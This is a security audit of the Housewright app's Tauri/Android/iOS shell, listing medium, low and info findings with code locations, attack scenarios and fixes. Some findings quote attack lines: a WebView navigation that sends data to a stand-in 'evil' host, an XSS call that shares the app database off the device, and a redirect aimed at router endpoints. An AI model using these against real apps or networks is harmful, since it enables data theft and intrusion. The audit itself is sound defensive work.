# Housewright native shell review (app/src-tauri), main @ 2083c66

tauri 2.12.7, wry 0.57.4, ureq 3.5.2, rustls 0.23.46. 0 Critical, 0 High, 3 Medium, 7 Low, 6 Info.

## SH-1 (Medium): backups and phone-to-phone transfer carry the DB, device secret and key chain; no Keystore/Keychain
Where: gen/android/app/src/main/AndroidManifest.xml:8-12 has no allowBackup / fullBackupContent / dataExtractionRules (defaults on). DB is filesDir/housewright.db (NativeCore.kt:195), blobs beside it (src/core.rs:255), keys in sync_state (crates/core/src/store.rs:146-152). iOS DB in Application Support/app.housewright/ (NativeCore.swift:39-46), backed up; no isExcludedFromBackup; empty entitlements.
Exposure: adb backup on Android 8-11 (minSdk 26); Google Auto Backup (<25 MB; readable by Google when no screen lock); device-to-device transfer copies everything; iCloud backup (Apple-readable without ADP); unencrypted Finder backups.
Attack (a): backup holder gets all records + device secret + key chain + server address: silent impersonation of that device, reads future sync until removed. (b) no attacker: a restored/transferred phone keeps the old phone's identity; both sign with the same device id and counters, protocol refuses; removing the old phone cuts the new one off.
Accepted? Partly: D-95 lists Keystore wrapping as TODO; iOS backup inclusion is open owner question Q-57; Android not mentioned.
Fix (minimal design):
1. Device-bound wrapping key: Android non-exportable AES-256-GCM key in AndroidKeyStore (no user auth; StrongBox when available); iOS 32 random bytes in Keychain with kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly. Expose wrap/unwrap through existing JNI and C bridges; store only ciphertext of device secret and key chain in sync_state.
2. Restored DB on a new phone: if unwrap fails, core keeps the data, drops the old identity, asks the person to pair this phone as a new device.
3. Backup rules: Android android:dataExtractionRules (API 31+, cloud-backup and device-transfer) and android:fullBackupContent (API 23-30); exclude file/housewright.db* and file/blobs/ if the owner wants no copies outside Housewright's own sync/export. iOS: isExcludedFromBackup on the app.housewright folder if Q-57 = exclude.
4. iOS data protection class: set CUFUA explicitly (not Complete: breaks background Done while locked).
Owner: backup policy decision (Q-57 and its Android twin).

## SH-2 (Medium): iOS view_file/share_file accept any absolute path
plugins/reminders/ios/Sources/RemindersPlugin.swift:231-251 (NSURL(fileURLWithPath: args.path) unchecked), :263-281 (UIActivityViewController). Path from JS (app/src/lib/files.ts:42). XSS -> invoke('plugin:reminders|share_file', {path:'<appdata>/housewright.db'}) + one tap = DB with sync_state leaves the device. Android protected because filesDir is not in FileProvider paths.
Fix: both natives: resolve symlinks, require the path inside <caches>/.../shared/ (Android File(cacheDir,"shared").canonicalPath). Better: save_for_viewer returns only the file name; native joins it onto the shared folder. Check mime against a native allow-list: pdf, jpeg/png/webp, csv, zip, text/plain.
Test: Swift and Kotlin unit tests of the helper (shared/x ok; housewright.db, shared/../housewright.db, symlink out: rejected).

## SH-3 (Medium, likely): sync/recall/hosting HTTP client follows redirects to any host and scheme
crates/sync/src/native.rs:21-28 sets only timeout and http_status_as_error(false); ureq 3 defaults max_redirects=10, https_only=false. Installed for everything at app/src-tauri/src/core.rs:259-261 (sync, recall feed RecallReceiver.kt:232, iOS background refresh Scheduler.swift:570, hosting). check_server_url (crates/sync/src/lib.rs:162-210) checks only the configured base URL. ManualFetch (src/lib.rs:125) and server provider client (crates/server/src/hosted/providers.rs:895) already use max_redirects(0).
Attack: hostile/compromised sync server answers 302 Location: http://192.168.1.1/apply.cgi?..: every device follows from inside the home (GET-CSRF against routers/NAS/cameras, LAN probing); redirect to http://attacker/ sends signed request headers in clear (defeats D-96).
Fix: .max_redirects(0), treat any 3xx as an error ("the server redirected; check its address").
Test: crates/sync/tests: local server returns 302 to a second listener; transport errors; second listener saw no connection.

## SH-4 (Low, accepted in SECURITY.md): shared files (recovery-key PDF, full backups) stay in cache/shared until next share
src/lib.rs:103-111. Fix: clear cache/shared at start and on every return to foreground (plugin onResume / Swift willEnterForeground) and when Quick Look is dismissed.

## SH-5 (Low): Android FileProvider exposes whole cache and external root
gen/android/app/src/main/res/xml/file_paths.xml:3-4 (external-path "." and cache-path "."), used by RemindersPlugin.kt:362-364 with a path from JS. Fix: only <cache-path name="shared" path="shared/"/>, drop external-path, plus the native check from SH-2.

## SH-6 (Low): nothing contains script once it runs in the WebView
No on_navigation handler (src/lib.rs:194-204): location='https://evil/?d='+data navigates the app WebView (CSP does not govern navigation). Native open_link allows http/https to any host (RemindersPlugin.kt:409, Plan.swift:176-179) against D-226/D-237; stricter rule only in JS safeHref (app/src/lib/links.ts:38-51).
Fix: on_navigation allowing only the app's own origin; Kotlin and Swift open_link mirror safeHref (https, tel, mailto; http only for localhost/127.0.0.1/[::1]; no userinfo).

## SH-7 (Low): manual downloader allows IP-literal and .local brand domains
crates/core/src/appliances/check.rs:181-189 and https_host (:51-75) accept 192.168.1.1 and nas.local; no resolved-address check (src/lib.rs:133-157). Fix: refuse IP literals and .local/.lan/.home.arpa/.internal/localhost in bundle checks; ManualFetch resolver refusing private/loopback/link-local addresses.

## SH-8 (Low): no FLAG_SECURE / iOS app-switcher cover on recovery key, pairing code, access-code screens
Fix: plugin command secure_screen(on): Android set/clear FLAG_SECURE; iOS cover view on resign-active. On only for those screens.

## SH-9 (Low): exported entry points accept untrusted input
RemindersPlugin.kt:307-325 takes housewright_action/housewright_task extras from any intent starting exported singleTask MainActivity (routes to #/task/<id>/reschedule or #/thing/<id>, App.svelte:51-57). BootReceiver.kt:12-23 exported, never checks the action (any app can make it reopen DB and reschedule alarms).
Fix: BootReceiver returns unless the action is one of the four in the manifest; per-install random token in launch intents built in AlarmReceiver.launch(), accept extras only when it matches (or non-exported trampoline).

## SH-10 (Low): task-hijack/tapjacking hardening missing
AndroidManifest.xml:13-18 singleTask with default taskAffinity; no filterTouchesWhenObscured. Fix: android:taskAffinity="", filterTouchesWhenObscured = true on the decor view/WebView.

## SH-11 (Info, owner): release signing and store export not configured
gen/android/app/build.gradle.kts:101-111 no release signingConfig; gen/apple/ExportOptions.plist method debugging; ITSAppUsesNonExemptEncryption not declared; PrivacyInfo.xcprivacy TODO.

## SH-12 (Info): verify WebView debugging/file access off in built release artefacts (apkanalyzer; chrome://inspect).

## SH-13 (Info): lock-screen notification content (AlarmReceiver.kt:79-122, Scheduler.swift:450-460): optional VISIBILITY_PRIVATE + generic public version; iOS hiddenPreviews placeholder.

## SH-14 (Info): capabilities/default.json grants all core:default; no app manifest scoping commands in build.rs. Fix: narrow; AppManifest::new().commands(&["api","api_upload","api_download","save_for_viewer","save_manual"]); consider freezePrototype.

## SH-15 (Info): reminders|test ships in release; acceptable.

## SH-16 (Info): desktop DB created with umask (src/core.rs:248-255; use 0700); no single-instance guard.

## Solid
No remote IPC, no dangerous flags, no asset protocol, CSP script-src 'self', cleartext off, PendingIntents explicit+immutable, receivers other than Boot not exported, open_link scheme allow-list, save_for_viewer cleans names, manual downloader redirect handling and size cap, no secrets in repo, no ATS exceptions, no updater.
